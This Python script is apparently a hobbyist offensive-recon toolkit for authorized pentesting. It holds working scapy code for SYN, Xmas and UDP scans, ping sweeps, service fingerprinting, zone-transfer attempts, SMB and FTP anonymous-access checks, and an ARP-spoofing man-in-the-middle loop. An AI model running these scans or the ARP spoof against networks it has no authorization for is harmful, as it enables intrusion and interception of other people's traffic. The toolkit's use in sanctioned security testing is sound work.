#!/usr/bin/env python3
"""
nettoolkit.py

A small offensive-recon toolkit I put together while studying TCP/IP for
pentesting / bug bounty work. It wraps a bunch of the classic techniques
(SYN/Xmas/UDP scanning, ICMP sweeps, ARP spoofing, DNS zone transfer,
fragmentation, basic SMB/FTP checks) into one CLI instead of juggling ten
different one-liners.

Defensive/blue-team side (ARP spoof detection, basic scan detection) is
planned for v2 - not in here yet.

READ THIS BEFORE YOU RUN ANYTHING
----------------------------------
Almost every command here talks to a target without its owner's software
asking it to - that's the definition of scanning/intrusion, no matter how
"light" it feels. Only point this at:
  - hosts/networks you own, or
  - a scope you have WRITTEN permission to test (bug bounty program, CTF
    box, client engagement with signed authorization, etc.)

You are the one responsible for how you use this, not the tool.

Setup:
    pip install scapy dnspython --break-system-packages
    # SYN/Xmas/UDP/ping/frag/arpspoof all need raw sockets -> run as root.

Changelog:
    v1.0 - first working version: subnet calc, syn/xmas/udp scan, ping
           sweep, banner grab, route table, AXFR attempt, frag test,
           arp spoof
    v1.1 - added: report export (json/csv/html), simple OS fingerprint
           guess on synscan, smb/ftp anonymous-access checks, multi-target
           input via file, authorization flag on every intrusive command
"""

import argparse
import csv
import html
import re
import ssl
import urllib.parse
import urllib.request
import ipaddress
import json
import os
import socket
import subprocess
import sys
import time

# scapy is heavy and not needed for every command, so it's only pulled in
# when something actually needs raw packets (keeps --help etc. snappy even
# if scapy isn't installed yet)
def _require_scapy():
    try:
        from scapy.all import IP, TCP, UDP, ICMP, send, sr1, fragment, ARP, Ether, srp
        return dict(IP=IP, TCP=TCP, UDP=UDP, ICMP=ICMP, send=send, sr1=sr1,
                     fragment=fragment, ARP=ARP, Ether=Ether, srp=srp)
    except ImportError:
        sys.exit("[!] Need scapy for this one. Install with:\n"
                  "    pip install scapy --break-system-packages")


def _require_root():
    try:
        if os.geteuid() != 0:
            sys.exit("[!] Needs root to build raw packets. Run it with sudo.")
    except AttributeError:
        pass  # no geteuid on Windows, just skip the check there


def _require_auth(args):
    """Every command that actually touches a target gates on this flag.
    It's not real protection, it's a speed bump + a reminder - but a
    reminder is better than nothing."""
    if not getattr(args, "i_have_authorization", False):
        sys.exit(
            "[!] This talks to a real target (scan / probe / spoof).\n"
            "    Only run it against something you own or have WRITTEN\n"
            "    permission to test. Re-run with --i-have-authorization\n"
            "    once that's actually true."
        )


def _parse_ports(ports_str):
    """Parse and validate comma-separated ports and ranges."""
    ports = set()
    if not ports_str or not ports_str.strip():
        raise ValueError("port list cannot be empty")
    for part in ports_str.split(","):
        part = part.strip()
        if not part:
            raise ValueError("empty item in port list")
        if "-" in part:
            pieces = part.split("-")
            if len(pieces) != 2:
                raise ValueError(f"invalid port range: {part}")
            start, end = (int(value) for value in pieces)
            if not (1 <= start <= end <= 65535):
                raise ValueError(f"invalid port range: {part} (valid range is 1-65535)")
            ports.update(range(start, end + 1))
        else:
            port = int(part)
            if not 1 <= port <= 65535:
                raise ValueError(f"invalid port: {port} (valid range is 1-65535)")
            ports.add(port)
        if len(ports) > 4096:
            raise ValueError("too many ports; limit is 4096 per run")
    return sorted(ports)


def _load_targets(target_arg, targets_file_arg):
    """Lets commands take either a single target or a text file (one
    host/ip per line, '#' comments allowed)."""
    if targets_file_arg:
        targets = []
        with open(targets_file_arg) as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    targets.append(line)
        if not targets:
            sys.exit(f"[!] {targets_file_arg} has no usable targets in it.")
        return targets
    if target_arg:
        return [target_arg]
    sys.exit("[!] Give me a target, or --targets-file with a list of them.")


def _save_report(rows, path):
    """rows = list of dicts, all with the same keys. Figures out json/csv/
    html from the file extension. Not fancy, just needs to produce
    something I can paste into a report or screenshot for a write-up."""
    if not rows:
        print("[*] Nothing to save - results list was empty.")
        return
    ext = path.rsplit(".", 1)[-1].lower() if "." in path else ""
    if ext == "json":
        with open(path, "w", encoding="utf-8") as f:
            json.dump(rows, f, indent=2, ensure_ascii=False)
    elif ext == "csv":
        columns = list(dict.fromkeys(key for row in rows for key in row.keys()))
        with open(path, "w", newline="", encoding="utf-8") as f:
            w = csv.DictWriter(f, fieldnames=columns, extrasaction="ignore")
            w.writeheader()
            w.writerows(rows)
    elif ext in ("html", "htm"):
        cols = list(dict.fromkeys(key for row in rows for key in row.keys()))
        report_html = ["<html><head><meta charset='utf-8'>",
                "<style>table{border-collapse:collapse;font-family:monospace}"
                "td,th{border:1px solid #999;padding:4px 10px}"
                "th{background:#222;color:#fff}</style></head><body>",
                "<table><tr>" + "".join(f"<th>{html.escape(str(c))}</th>" for c in cols) + "</tr>"]
        for row in rows:
            report_html.append("<tr>" + "".join(
                f"<td>{html.escape(str(row.get(c, '')))}</td>" for c in cols
            ) + "</tr>")
        report_html.append("</table></body></html>")
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(report_html))
    else:
        # don't silently lose results just because the extension was wrong
        fallback = path + ".json"
        with open(fallback, "w", encoding="utf-8") as f:
            json.dump(rows, f, indent=2, ensure_ascii=False)
        print(f"[!] Didn't recognize '.{ext}', saved as json instead: {fallback}")
        return
    print(f"[*] Report saved -> {path}")


def _guess_os(ttl, window):
    """Quick and dirty OS guess from TTL + TCP window size. This is NOT
    reliable (middleboxes, custom kernels, VPNs all mess with it) - it's a
    hint, same as nmap's -O is a hint, not a fact."""
    if ttl is None:
        return "unknown (no TCP response captured)"
    if ttl <= 64:
        base, name = 64, "Linux / Unix / macOS"
    elif ttl <= 128:
        base, name = 128, "Windows"
    else:
        base, name = 255, "network gear / older Unix (e.g. Cisco, Solaris)"
    hops = base - ttl
    return f"probably {name}  (TTL={ttl}, ~{hops} hop(s) away, window={window})"


# ---------------------------------------------------------------------
# subnetting
# ---------------------------------------------------------------------
def cmd_subnet(args):
    net = ipaddress.ip_network(args.cidr, strict=False)
    host_bits = net.max_prefixlen - net.prefixlen
    total = 2 ** host_bits
    usable = max(total - 2, 0) if net.version == 4 and net.prefixlen < 31 else total

    print(f"Network:            {net}")
    print(f"Network address:    {net.network_address}")
    if net.version == 4:
        print(f"Netmask:            {net.netmask}")
        print(f"Broadcast address:  {net.broadcast_address}")
    print(f"Host bits:          {host_bits}")
    print(f"Total addresses:    {total:,}")
    print(f"Usable addresses:   {usable:,}")
    if usable:
        # Avoid materializing every address, which can exhaust memory on large IPv6 networks.
        if net.version == 4 and net.prefixlen < 31:
            first_host = net.network_address + 1
            last_host = net.broadcast_address - 1
        else:
            first_host = net.network_address
            last_host = net.broadcast_address
        print(f"First host:         {first_host}")
        print(f"Last host:          {last_host}")
    else:
        print("First host:         -")
        print("Last host:          -")


# ---------------------------------------------------------------------
# SYN scan (+ OS guess, report export, multi-target)
# ---------------------------------------------------------------------
def cmd_synscan(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()
    ports = _parse_ports(args.ports)
    targets = _load_targets(args.target, args.targets_file)

    all_rows = []
    for target in targets:
        print(f"[*] SYN scan on {target} ({len(ports)} ports)...")
        open_ports = []
        fingerprint_pkt = None  # first SYN-ACK we get back, used for the OS guess

        for port in ports:
            pkt = s["IP"](dst=target) / s["TCP"](dport=port, flags="S")
            resp = s["sr1"](pkt, timeout=args.timeout, verbose=0)

            if resp is None:
                status = "filtered/no response"
            elif resp.haslayer(s["TCP"]) and resp[s["TCP"]].flags == 0x12:  # SYN-ACK
                status = "open"
                open_ports.append(port)
                if fingerprint_pkt is None:
                    fingerprint_pkt = resp
                # close the half-open connection cleanly, no reason to leave
                # junk sitting in the target's SYN queue
                rst = s["IP"](dst=target) / s["TCP"](dport=port, flags="R",
                                                       seq=resp[s["TCP"]].ack)
                s["send"](rst, verbose=0)
            elif resp.haslayer(s["TCP"]) and resp[s["TCP"]].flags == 0x14:  # RST-ACK
                status = "closed"
            else:
                status = f"unexpected ({resp.summary()})"

            print(f"  {target}:{port:<5} {status}")
            all_rows.append({"target": target, "port": port, "status": status})

        print(f"[*] {target}: open ports = {open_ports if open_ports else 'none'}")
        if fingerprint_pkt is not None:
            ttl = fingerprint_pkt[s["IP"]].ttl
            window = fingerprint_pkt[s["TCP"]].window
            print(f"[*] {target}: OS guess -> {_guess_os(ttl, window)}")
        print()

    if args.output:
        _save_report(all_rows, args.output)


# ---------------------------------------------------------------------
# Service inventory / version hints (non-exploitative assessment)
# ---------------------------------------------------------------------
_COMMON_SERVICES = {
    21: "FTP", 22: "SSH", 25: "SMTP", 53: "DNS", 80: "HTTP",
    110: "POP3", 143: "IMAP", 139: "NetBIOS", 443: "HTTPS",
    445: "SMB", 587: "SMTP submission", 993: "IMAPS", 995: "POP3S",
    1433: "Microsoft SQL Server", 1521: "Oracle DB", 3306: "MySQL/MariaDB",
    3389: "RDP", 5432: "PostgreSQL", 5900: "VNC", 6379: "Redis",
    8080: "HTTP alternate", 8443: "HTTPS alternate",
}

_VERSION_PATTERNS = [
    (r"OpenSSH[_/ ]([0-9][A-Za-z0-9._p+-]*)", "OpenSSH"),
    (r"Apache/([0-9][0-9.]+)", "Apache httpd"),
    (r"nginx/([0-9][0-9.]+)", "nginx"),
    (r"Microsoft-IIS/([0-9][0-9.]+)", "Microsoft IIS"),
    (r"lighttpd/([0-9][0-9.]+)", "lighttpd"),
    (r"vsftpd\s+([0-9][0-9.]+)", "vsftpd"),
    (r"ProFTPD\s+([0-9][0-9.]+)", "ProFTPD"),
    (r"Exim\s+([0-9][0-9.]+)", "Exim"),
    (r"Postfix", "Postfix"),
    (r"OpenSSL[/ ]([0-9][A-Za-z0-9._+-]*)", "OpenSSL"),
    (r"SimpleHTTP/([0-9][0-9.]+)", "Python SimpleHTTP"),
    (r"Python/([0-9][0-9.]+)", "Python"),
]


def _identify_version(text):
    for pattern, product in _VERSION_PATTERNS:
        match = re.search(pattern, text or "", re.IGNORECASE)
        if match:
            version = match.group(1) if match.lastindex else "unknown"
            return product, version
    return None, None


def _read_socket_text(sock, limit=4096):
    try:
        return sock.recv(limit).decode("utf-8", errors="replace")
    except (socket.timeout, OSError):
        return ""


def _probe_service(target, port, timeout):
    """Connect once, collect a service greeting or HTTP response, and close."""
    result = {
        "target": target, "port": port,
        "service": _COMMON_SERVICES.get(port, "unknown"),
        "state": "closed", "product": "", "version": "",
        "server_header": "", "http_status": "", "tls": "",
        "http_findings": [], "evidence": "",
    }
    sock = None
    try:
        sock = socket.create_connection((target, port), timeout=timeout)
        sock.settimeout(timeout)
        result["state"] = "open"
        is_tls = port in (443, 465, 636, 993, 995, 8443)
        if is_tls:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            server_name = None
            try:
                ipaddress.ip_address(target)
            except ValueError:
                server_name = target
            sock = context.wrap_socket(sock, server_hostname=server_name)
            result["tls"] = f"{sock.version() or 'TLS'}; cipher={sock.cipher()[0] if sock.cipher() else 'unknown'}"

        if port in (80, 443, 3000, 5000, 5001, 7000, 8000, 8080, 8081, 8443, 8765, 8888, 9000, 9001, 9443):
            host_header = target.replace("\r", "").replace("\n", "")
            request = f"HEAD / HTTP/1.0\r\nHost: {host_header}\r\nUser-Agent: NetToolKit/1.2\r\nConnection: close\r\n\r\n"
            sock.sendall(request.encode("ascii", errors="ignore"))
            response = _read_socket_text(sock)
            if response:
                first_line = response.splitlines()[0] if response.splitlines() else ""
                if first_line.startswith("HTTP/"):
                    result["http_status"] = first_line
                response_headers = {}
                for line in response.splitlines()[1:]:
                    if ":" in line:
                        key, value = line.split(":", 1)
                        response_headers[key.strip().lower()] = value.strip()
                result["server_header"] = response_headers.get("server", "")[:200]
                if response_headers.get("x-powered-by"):
                    result["evidence"] += f"X-Powered-By: {response_headers['x-powered-by'][:150]} | "
                # These are review hints, not proof of an exploitable vulnerability.
                checks = [
                    ("x-content-type-options", "X-Content-Type-Options header is missing"),
                    ("content-security-policy", "Content-Security-Policy header is missing"),
                    ("x-frame-options", "X-Frame-Options header is missing"),
                    ("referrer-policy", "Referrer-Policy header is missing"),
                ]
                for header_name, message in checks:
                    if header_name not in response_headers:
                        result["http_findings"].append(message)
                if is_tls and "strict-transport-security" not in response_headers:
                    result["http_findings"].append("Strict-Transport-Security header is missing")
                if result["server_header"]:
                    result["http_findings"].append("Server response header is disclosed (information exposure; context-dependent)")
                result["evidence"] += first_line[:200]
        else:
            greeting = _read_socket_text(sock, 2048).strip()
            result["evidence"] = greeting[:300]

        identification_text = " ".join((result["server_header"], result["evidence"]))
        product, version = _identify_version(identification_text)
        if product:
            result["product"] = product
            result["version"] = version
        elif result["server_header"]:
            result["product"] = result["server_header"].split("/")[0][:80]
        elif result["evidence"].startswith("SSH-"):
            result["product"] = "SSH service (version string not recognized)"
        return result
    except (socket.timeout, TimeoutError):
        result["state"] = "filtered_or_timeout"
        result["evidence"] = "Connection timed out"
        return result
    except ConnectionRefusedError:
        result["state"] = "closed"
        return result
    except ssl.SSLError as exc:
        result["state"] = "open_tls_error"
        result["evidence"] = str(exc)[:200]
        return result
    except OSError as exc:
        result["state"] = "unreachable_or_error"
        result["evidence"] = str(exc)[:200]
        return result
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass


def _nvd_candidates(product, version, timeout=10, limit=5):
    """Return unverified NVD search candidates; this does not prove exploitability."""
    if not product or not version:
        return []
    query = f"{product} {version}"
    params = urllib.parse.urlencode({"keywordSearch": query, "resultsPerPage": limit})
    url = "https://services.nvd.nist.gov/rest/json/cves/2.0?" + params
    request = urllib.request.Request(
        url, headers={"User-Agent": "NetToolKit/1.2 security-research"}
    )
    with urllib.request.urlopen(request, timeout=timeout) as response:
        data = json.loads(response.read().decode("utf-8"))
    candidates = []
    for item in data.get("vulnerabilities", []):
        cve = item.get("cve", {})
        descriptions = cve.get("descriptions", [])
        description = next(
            (entry.get("value", "") for entry in descriptions if entry.get("lang") == "en"),
            "No English description available.",
        )
        severity = "Unknown"
        metrics = cve.get("metrics", {})
        for metric_key in ("cvssMetricV40", "cvssMetricV31", "cvssMetricV30", "cvssMetricV2"):
            entries = metrics.get(metric_key, [])
            if entries:
                cvss = entries[0].get("cvssData", {})
                severity = cvss.get("baseSeverity") or str(cvss.get("baseScore", "Unknown"))
                break
        candidates.append({
            "cve": cve.get("id", "Unknown"),
            "severity": severity,
            "description": description[:350],
            "source": "NVD keyword search; verify affected CPE/version ranges manually",
        })
    return candidates


def cmd_serviceaudit(args):
    _require_auth(args)
    if not (0.2 <= args.timeout <= 15):
        sys.exit("[!] Timeout must be between 0.2 and 15 seconds.")
    try:
        ports = _parse_ports(args.ports)
    except (ValueError, TypeError) as exc:
        sys.exit(f"[!] Invalid ports: {exc}")
    print(f"[*] Service inventory for {args.target} ({len(ports)} TCP ports)")
    rows = []
    for port in ports:
        row = _probe_service(args.target, port, args.timeout)
        rows.append(row)
        state = row["state"]
        summary = row["product"]
        if row["version"]:
            summary += " " + row["version"]
        if row["server_header"] and not summary:
            summary = row["server_header"]
        if row["http_status"]:
            summary += (" | " if summary else "") + row["http_status"]
        if row["tls"]:
            summary += (" | " if summary else "") + row["tls"]
        print(f"  {args.target}:{port:<5} {state:<20} {summary or row['service']}")
        for finding in row.get("http_findings", []):
            print(f"      [review] {finding}")

    if args.cve_lookup:
        print("\n[*] Looking up possible CVE references in the NVD (online lookup).")
        print("[!] Results are candidates only; product/version matching and affected ranges need manual verification.")
        seen = set()
        for row in rows:
            key = (row["product"], row["version"])
            if row["state"] != "open" or not all(key) or key in seen:
                continue
            seen.add(key)
            try:
                candidates = _nvd_candidates(*key, timeout=args.timeout, limit=args.max_cves)
                row["cve_candidates"] = candidates
                print(f"\n  {key[0]} {key[1]}:")
                if not candidates:
                    print("    No candidates returned by the NVD keyword search.")
                for cve in candidates:
                    print(f"    {cve['cve']} [{cve['severity']}] {cve['description']}")
            except Exception as exc:
                print(f"    [!] NVD lookup failed for {key[0]} {key[1]}: {exc}")
            # NVD rate-limits unauthenticated requests; avoid rapid repeated queries.
            if len(seen) > 1:
                time.sleep(6)

    if args.output:
        _save_report(rows, args.output)
    print("\n[*] Finished. An open port or version match is not, by itself, proof of a vulnerability.")


# ---------------------------------------------------------------------
# Xmas scan
# ---------------------------------------------------------------------
def cmd_xmasscan(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()
    ports = _parse_ports(args.ports)
    print(f"[*] Xmas scan on {args.target} ({len(ports)} ports)...")
    rows = []
    for port in ports:
        pkt = s["IP"](dst=args.target) / s["TCP"](dport=port, flags="FPU")
        resp = s["sr1"](pkt, timeout=args.timeout, verbose=0)
        if resp is None:
            status = "open or filtered (no response, per RFC 793)"
        elif resp.haslayer(s["TCP"]) and resp[s["TCP"]].flags == 0x14:
            status = "closed (got RST)"
        else:
            status = f"unexpected ({resp.summary()})"
        print(f"  port {port:>5}: {status}")
        rows.append({"target": args.target, "port": port, "status": status})
    if args.output:
        _save_report(rows, args.output)


# ---------------------------------------------------------------------
# UDP scan
# ---------------------------------------------------------------------
def cmd_udpscan(args):
    _require_auth(args)
    s = _require_scapy()
    ports = _parse_ports(args.ports)
    targets = _load_targets(args.target, args.targets_file)

    all_rows = []
    for target in targets:
        print(f"[*] UDP scan on {target} ({len(ports)} ports)...")
        for port in ports:
            pkt = s["IP"](dst=target) / s["UDP"](dport=port)
            resp = s["sr1"](pkt, timeout=args.timeout, verbose=0)
            if resp is None:
                status = "open or filtered (no response)"
            elif resp.haslayer(s["ICMP"]):
                t, c = resp.getlayer(s["ICMP"]).type, resp.getlayer(s["ICMP"]).code
                status = "closed (port-unreachable)" if (t, c) == (3, 3) else f"filtered (ICMP {t}/{c})"
            else:
                status = "open (got a direct reply)"
            print(f"  {target}:{port:<5} {status}")
            all_rows.append({"target": target, "port": port, "status": status})

    if args.output:
        _save_report(all_rows, args.output)


# ---------------------------------------------------------------------
# ping sweep
# ---------------------------------------------------------------------
def cmd_pingsweep(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()
    net = ipaddress.ip_network(args.cidr, strict=False)
    print(f"[*] Sweeping {net} - might take a bit on a big range...")
    rows = []
    for ip in net.hosts():
        resp = s["sr1"](s["IP"](dst=str(ip)) / s["ICMP"](), timeout=args.timeout, verbose=0)
        if resp is not None:
            print(f"  {ip}  alive")
            rows.append({"ip": str(ip), "status": "alive"})
    print(f"[*] Live hosts: {len(rows)}")
    if args.output:
        _save_report(rows, args.output)


# ---------------------------------------------------------------------
# banner grab (plain socket, no raw packets needed)
# ---------------------------------------------------------------------
def cmd_banner(args):
    _require_auth(args)
    print(f"[*] Grabbing banner from {args.target}:{args.port} ...")
    try:
        with socket.create_connection((args.target, args.port), timeout=args.timeout) as sock:
            try:
                sock.sendall(b"HEAD / HTTP/1.0\r\n\r\n")  # harmless if the service ignores it
            except OSError:
                pass
            sock.settimeout(args.timeout)
            data = sock.recv(1024)
            print(data.decode(errors="replace").strip() or "(empty response)")
    except Exception as exc:
        print(f"[!] couldn't connect: {exc}")


# ---------------------------------------------------------------------
# routing table
# ---------------------------------------------------------------------
def cmd_route(_args):
    print("[*] current routing table:\n")
    try:
        out = subprocess.run(["ip", "route"], capture_output=True, text=True, check=True)
        print(out.stdout)
    except Exception:
        try:
            out = subprocess.run(["route", "-n"], capture_output=True, text=True, check=True)
            print(out.stdout)
        except Exception as exc:
            print(f"[!] couldn't read routing table: {exc}")


# ---------------------------------------------------------------------
# DNS zone transfer attempt
# ---------------------------------------------------------------------
def cmd_axfr(args):
    _require_auth(args)
    try:
        import dns.query
        import dns.zone
    except ImportError:
        sys.exit("[!] Need dnspython for this. pip install dnspython --break-system-packages")
    print(f"[*] trying AXFR for {args.domain} via {args.nameserver} ...")
    try:
        z = dns.zone.from_xfr(dns.query.xfr(args.nameserver, args.domain, timeout=args.timeout))
        names = sorted(z.nodes.keys(), key=str)
        print(f"[+] zone transfer worked! {len(names)} records:")
        for n in names:
            print(f"  {n}")
    except Exception as exc:
        print(f"[-] failed (expected on pretty much any modern server): {exc}")


# ---------------------------------------------------------------------
# fragmentation test
# ---------------------------------------------------------------------
def cmd_fragtest(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()
    payload = s["IP"](dst=args.target) / s["UDP"](dport=args.port) / (b"A" * 1200)
    frags = list(s["fragment"](payload, fragsize=args.fragsize))
    print(f"[*] splitting into {len(frags)} fragment(s) (fragsize={args.fragsize}B) -> "
          f"{args.target}:{args.port}")
    for i, frag in enumerate(frags, 1):
        s["send"](frag, verbose=0)
        print(f"  sent {i}/{len(frags)} (offset={frag.frag * 8})")
    print("[*] done - check the target in Wireshark to see how it reassembles these.")


# ---------------------------------------------------------------------
# SMB null-session check
# ---------------------------------------------------------------------
def cmd_smbcheck(args):
    _require_auth(args)
    print(f"[*] checking SMB null session on {args.target} ...")
    try:
        out = subprocess.run(
            ["smbclient", "-L", f"//{args.target}", "-N"],
            capture_output=True, text=True, timeout=args.timeout,
        )
    except FileNotFoundError:
        print("[!] smbclient isn't installed. On Kali: sudo apt install smbclient")
        print(f"    (or run manually: smbclient -L //{args.target} -N)")
        return
    except subprocess.TimeoutExpired:
        print("[!] timed out - port 445 might be filtered.")
        return

    combined = (out.stdout or "") + (out.stderr or "")
    if "NT_STATUS_ACCESS_DENIED" in combined or "NT_STATUS_LOGON_FAILURE" in combined:
        print("[-] null session rejected (good - anonymous access is disabled)")
    elif out.returncode == 0 and "Sharename" in combined:
        print("[+] null session ALLOWED - anonymous user can list shares:")
        print(combined)
    else:
        print("[?] inconclusive, raw output below:")
        print(combined or "(nothing came back)")


# ---------------------------------------------------------------------
# FTP anonymous login check
# ---------------------------------------------------------------------
def cmd_ftpcheck(args):
    _require_auth(args)
    import ftplib
    print(f"[*] checking anonymous FTP login on {args.target}:{args.port} ...")
    try:
        ftp = ftplib.FTP()
        ftp.connect(args.target, args.port, timeout=args.timeout)
        welcome = ftp.getwelcome()
        ftp.login()  # no args = anonymous/anonymous
        print("[+] anonymous login ALLOWED")
        print(f"    banner: {welcome}")
        try:
            listing = ftp.nlst()
            print(f"    can list root dir ({len(listing)} entries): {listing[:10]}")
        except Exception:
            print("    logged in, but couldn't list the root directory")
        ftp.quit()
    except ftplib.error_perm as exc:
        print(f"[-] anonymous login rejected: {exc}")
    except Exception as exc:
        print(f"[!] couldn't connect: {exc}")


# ---------------------------------------------------------------------
# ARP spoofing
# ---------------------------------------------------------------------
def cmd_arpspoof(args):
    _require_auth(args)
    _require_root()
    s = _require_scapy()

    def get_mac(ip):
        ans, _ = s["srp"](s["Ether"](dst="ff:ff:ff:ff:ff:ff") / s["ARP"](pdst=ip),
                           timeout=2, verbose=0)
        for _, rcv in ans:
            return rcv.hwsrc
        return None

    victim_mac = get_mac(args.victim)
    gateway_mac = get_mac(args.gateway)
    if not victim_mac or not gateway_mac:
        sys.exit("[!] couldn't resolve a MAC for one of these - are they both on this LAN?")

    print(f"[*] victim {args.victim} ({victim_mac})  |  gateway {args.gateway} ({gateway_mac})")
    print("[*] spoofing started, Ctrl+C to stop and put the ARP tables back.")
    try:
        while True:
            s["send"](s["ARP"](op=2, pdst=args.victim, hwdst=victim_mac, psrc=args.gateway), verbose=0)
            s["send"](s["ARP"](op=2, pdst=args.gateway, hwdst=gateway_mac, psrc=args.victim), verbose=0)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] restoring real ARP entries...")
        for _ in range(5):
            s["send"](s["ARP"](op=2, pdst=args.victim, hwdst=victim_mac,
                                psrc=args.gateway, hwsrc=gateway_mac), verbose=0)
            s["send"](s["ARP"](op=2, pdst=args.gateway, hwdst=gateway_mac,
                                psrc=args.victim, hwsrc=victim_mac), verbose=0)
        print("[*] done.")


# ---------------------------------------------------------------------
# CLI wiring
# ---------------------------------------------------------------------
def _add_auth_flag(sp):
    sp.add_argument("--i-have-authorization", action="store_true",
                     help="you actually have permission to test this target")


def build_parser():
    p = argparse.ArgumentParser(
        prog="nettoolkit.py",
        description="TCP/IP assessment toolkit for authorized security testing.")
    sub = p.add_subparsers(dest="command", required=True)

    sp = sub.add_parser("subnet", help="subnet math (CIDR breakdown)")
    sp.add_argument("cidr", help="e.g. 10.10.50.17/24")
    sp.set_defaults(func=cmd_subnet)

    sp = sub.add_parser("synscan", help="half-open SYN scan + OS guess")
    sp.add_argument("target", nargs="?", help="single target (omit if using --targets-file)")
    sp.add_argument("--targets-file", help="text file, one host per line")
    sp.add_argument("-p", "--ports", default="1-1024")
    sp.add_argument("-t", "--timeout", type=float, default=1.0)
    sp.add_argument("-o", "--output", help="save results: .json / .csv / .html")
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_synscan)

    sp = sub.add_parser("serviceaudit", help="identify exposed TCP services and version hints")
    sp.add_argument("target", help="single authorized IP address or hostname")
    sp.add_argument("-p", "--ports", default="21,22,25,80,443,445,3306,3389,5432,8080,8443",
                    help="comma-separated ports/ranges (max 4096 ports)")
    sp.add_argument("-t", "--timeout", type=float, default=2.0)
    sp.add_argument("-o", "--output", help="save results: .json / .csv / .html")
    sp.add_argument("--cve-lookup", action="store_true",
                    help="query NVD for possible CVE references; results require manual verification")
    sp.add_argument("--max-cves", type=int, default=5, choices=range(1, 11), metavar="1-10")
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_serviceaudit)

    sp = sub.add_parser("xmasscan", help="Xmas scan (FIN+PSH+URG)")
    sp.add_argument("target")
    sp.add_argument("-p", "--ports", default="1-1024")
    sp.add_argument("-t", "--timeout", type=float, default=1.0)
    sp.add_argument("-o", "--output", help="save results: .json / .csv / .html")
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_xmasscan)

    sp = sub.add_parser("udpscan", help="UDP port scan")
    sp.add_argument("target", nargs="?")
    sp.add_argument("--targets-file")
    sp.add_argument("-p", "--ports", default="53,67,69,123,161")
    sp.add_argument("-t", "--timeout", type=float, default=2.0)
    sp.add_argument("-o", "--output", help="save results: .json / .csv / .html")
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_udpscan)

    sp = sub.add_parser("pingsweep", help="find live hosts via ICMP")
    sp.add_argument("cidr", help="e.g. 192.168.1.0/24")
    sp.add_argument("-t", "--timeout", type=float, default=1.0)
    sp.add_argument("-o", "--output", help="save results: .json / .csv / .html")
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_pingsweep)

    sp = sub.add_parser("banner", help="grab a service banner")
    sp.add_argument("target")
    sp.add_argument("port", type=int)
    sp.add_argument("-t", "--timeout", type=float, default=3.0)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_banner)

    sp = sub.add_parser("route", help="show the routing table")
    sp.set_defaults(func=cmd_route)

    sp = sub.add_parser("axfr", help="try a DNS zone transfer")
    sp.add_argument("domain")
    sp.add_argument("nameserver")
    sp.add_argument("-t", "--timeout", type=float, default=5.0)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_axfr)

    sp = sub.add_parser("fragtest", help="send a fragmented UDP payload")
    sp.add_argument("target")
    sp.add_argument("port", type=int)
    sp.add_argument("--fragsize", type=int, default=8)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_fragtest)

    sp = sub.add_parser("smbcheck", help="check for SMB null-session access")
    sp.add_argument("target")
    sp.add_argument("-t", "--timeout", type=float, default=10.0)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_smbcheck)

    sp = sub.add_parser("ftpcheck", help="check for anonymous FTP login")
    sp.add_argument("target")
    sp.add_argument("port", type=int, nargs="?", default=21)
    sp.add_argument("-t", "--timeout", type=float, default=5.0)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_ftpcheck)

    sp = sub.add_parser("arpspoof", help="ARP spoof between two hosts (local MITM)")
    sp.add_argument("--victim", required=True)
    sp.add_argument("--gateway", required=True)
    sp.add_argument("--iface", required=True)
    sp.add_argument("--interval", type=float, default=2.0)
    _add_auth_flag(sp)
    sp.set_defaults(func=cmd_arpspoof)

    return p


def main():
    args = build_parser().parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
